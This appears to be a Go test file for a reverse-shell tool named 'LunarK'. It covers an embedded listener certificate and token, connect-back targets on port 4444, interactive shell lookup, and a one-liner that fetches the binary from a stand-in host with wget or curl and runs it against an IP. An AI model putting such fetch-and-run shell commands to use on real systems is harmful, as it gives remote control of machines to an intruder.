package main

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func TestEmbeddedCredentials(t *testing.T) {
	cert, fingerprint, err := loadEmbeddedListenerConfig()
	if err != nil {
		t.Fatalf("loadEmbeddedListenerConfig: %v", err)
	}
	if len(cert.Certificate) == 0 {
		t.Fatal("embedded certificate has no leaf")
	}
	if fingerprint != embeddedFingerprint {
		t.Fatalf("fingerprint = %s, want %s", fingerprint, embeddedFingerprint)
	}
	if len(embeddedToken) != 43 {
		t.Fatalf("embeddedToken length = %d, want 43", len(embeddedToken))
	}
	for _, r := range embeddedToken {
		if !(r >= 'a' && r <= 'z') && !(r >= 'A' && r <= 'Z') && !(r >= '0' && r <= '9') && r != '-' && r != '_' {
			t.Fatalf("embeddedToken contains unexpected character %q", r)
		}
	}
}

func TestNormalizeConnectTarget(t *testing.T) {
	tests := []struct {
		in      string
		want    string
		wantErr bool
	}{
		{"10.0.3.4", "10.0.3.4:4444", false},
		{"10.0.3.4:5555", "10.0.3.4:5555", false},
		{"example.com", "example.com:4444", false},
		{"example.com:443", "example.com:443", false},
		{"::1", "[::1]:4444", false},
		{"[::1]", "[::1]:4444", false},
		{"[::1]:5555", "[::1]:5555", false},
		{"127.0.0.1:", "", true},
		{":4444", "", true},
		{"host:bad", "", true},
		{"host:70000", "", true},
		{"", "", true},
	}
	for _, tt := range tests {
		got, err := normalizeConnectTarget(tt.in)
		if tt.wantErr {
			if err == nil {
				t.Errorf("normalizeConnectTarget(%q) = %q, want error", tt.in, got)
			}
			continue
		}
		if err != nil {
			t.Errorf("normalizeConnectTarget(%q) error: %v", tt.in, err)
			continue
		}
		if got != tt.want {
			t.Errorf("normalizeConnectTarget(%q) = %q, want %q", tt.in, got, tt.want)
		}
	}
}

func TestMinimalOneLiner(t *testing.T) {
	target := formatRemoteTarget("10.0.3.4", 4444)
	if target != "10.0.3.4" {
		t.Fatalf("formatRemoteTarget default port = %q, want 10.0.3.4", target)
	}
	if got := formatRemoteTarget("10.0.3.4", 5555); got != "10.0.3.4:5555" {
		t.Fatalf("formatRemoteTarget non-default port = %q", got)
	}
	if got := formatRemoteTarget("::1", 4444); got != "[::1]:4444" {
		t.Fatalf("formatRemoteTarget ipv6 = %q", got)
	}
	line := buildOneLiner("https://example.test/LunarK", target)
	if !strings.Contains(line, "wget -qO ./LunarK https://example.test/LunarK") {
		t.Fatalf("one-liner does not download into current directory: %s", line)
	}
	if !strings.Contains(line, "-o ./LunarK") {
		t.Fatalf("one-liner curl fallback does not write ./LunarK: %s", line)
	}
	if !strings.Contains(line, "./LunarK 10.0.3.4") {
		t.Fatalf("one-liner does not invoke minimal target: %s", line)
	}
	for _, banned := range []string{"--fingerprint", "--token", "--shell", " connect ", "/tmp/"} {
		if strings.Contains(line, banned) {
			t.Fatalf("one-liner should not contain %q: %s", banned, line)
		}
	}
}

func TestResolveShellFallsBackOutsidePath(t *testing.T) {
	t.Setenv("PATH", t.TempDir())

	path, err := resolveShell("")
	if err != nil {
		t.Fatalf("resolveShell with empty PATH: %v", err)
	}
	switch filepath.Base(path) {
	case "bash", "sh", "ash", "dash", "zsh":
	default:
		t.Fatalf("resolveShell returned unexpected shell %q", path)
	}

	if _, err := resolveShell("definitely-not-a-real-shell-xyz"); err == nil {
		t.Fatal("resolveShell accepted a nonexistent explicit shell")
	}

	path, err = resolveFirstShell([]string{"definitely-not-a-real-shell-xyz", "sh"})
	if err != nil {
		t.Fatalf("resolveFirstShell fallback: %v", err)
	}
	if filepath.Base(path) != "sh" {
		t.Fatalf("resolveFirstShell fallback = %q, want sh", path)
	}
}

func TestFindExecutableAndShellArgs(t *testing.T) {
	dir := t.TempDir()
	t.Setenv("PATH", dir)
	script := filepath.Join(dir, "custom-shell")
	if err := os.WriteFile(script, []byte("#!/bin/sh\n"), 0o755); err != nil {
		t.Fatal(err)
	}
	if got, ok := findExecutable("custom-shell"); !ok || got != script {
		t.Fatalf("findExecutable(custom-shell) = %q, %v; want %q, true", got, ok, script)
	}
	if got, ok := findExecutable(script); !ok || got != script {
		t.Fatalf("findExecutable(abs path) = %q, %v; want %q, true", got, ok, script)
	}
	if _, ok := findExecutable(filepath.Join(dir, "missing")); ok {
		t.Fatal("findExecutable found a nonexistent path")
	}

	if args := shellArgs("/bin/bash"); len(args) != 1 || args[0] != "-li" {
		t.Fatalf("shellArgs(bash) = %v, want [-li]", args)
	}
	if args := shellArgs("/bin/sh"); len(args) != 1 || args[0] != "-i" {
		t.Fatalf("shellArgs(sh) = %v, want [-i]", args)
	}
	if args := shellArgs("/usr/bin/dash"); len(args) != 1 || args[0] != "-i" {
		t.Fatalf("shellArgs(dash) = %v, want [-i]", args)
	}
}
